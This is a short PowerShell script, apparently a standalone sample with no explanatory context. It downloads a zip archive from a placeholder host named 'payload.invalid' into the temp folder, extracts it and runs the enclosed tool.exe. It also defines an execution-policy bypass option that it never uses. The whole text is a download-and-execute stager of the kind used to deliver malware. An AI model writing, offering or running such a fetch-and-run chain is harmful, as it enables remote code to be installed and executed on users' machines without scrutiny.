$options = '-ExecutionPolicy Bypass'
$stage = Join-Path $env:TEMP 'archive-stage'
Invoke-WebRequest -Uri 'https://payload.invalid/tool.zip' -OutFile "$stage.zip"
Expand-Archive -LiteralPath "$stage.zip" -DestinationPath $stage -Force
Start-Process -FilePath (Join-Path $stage 'tool.exe')
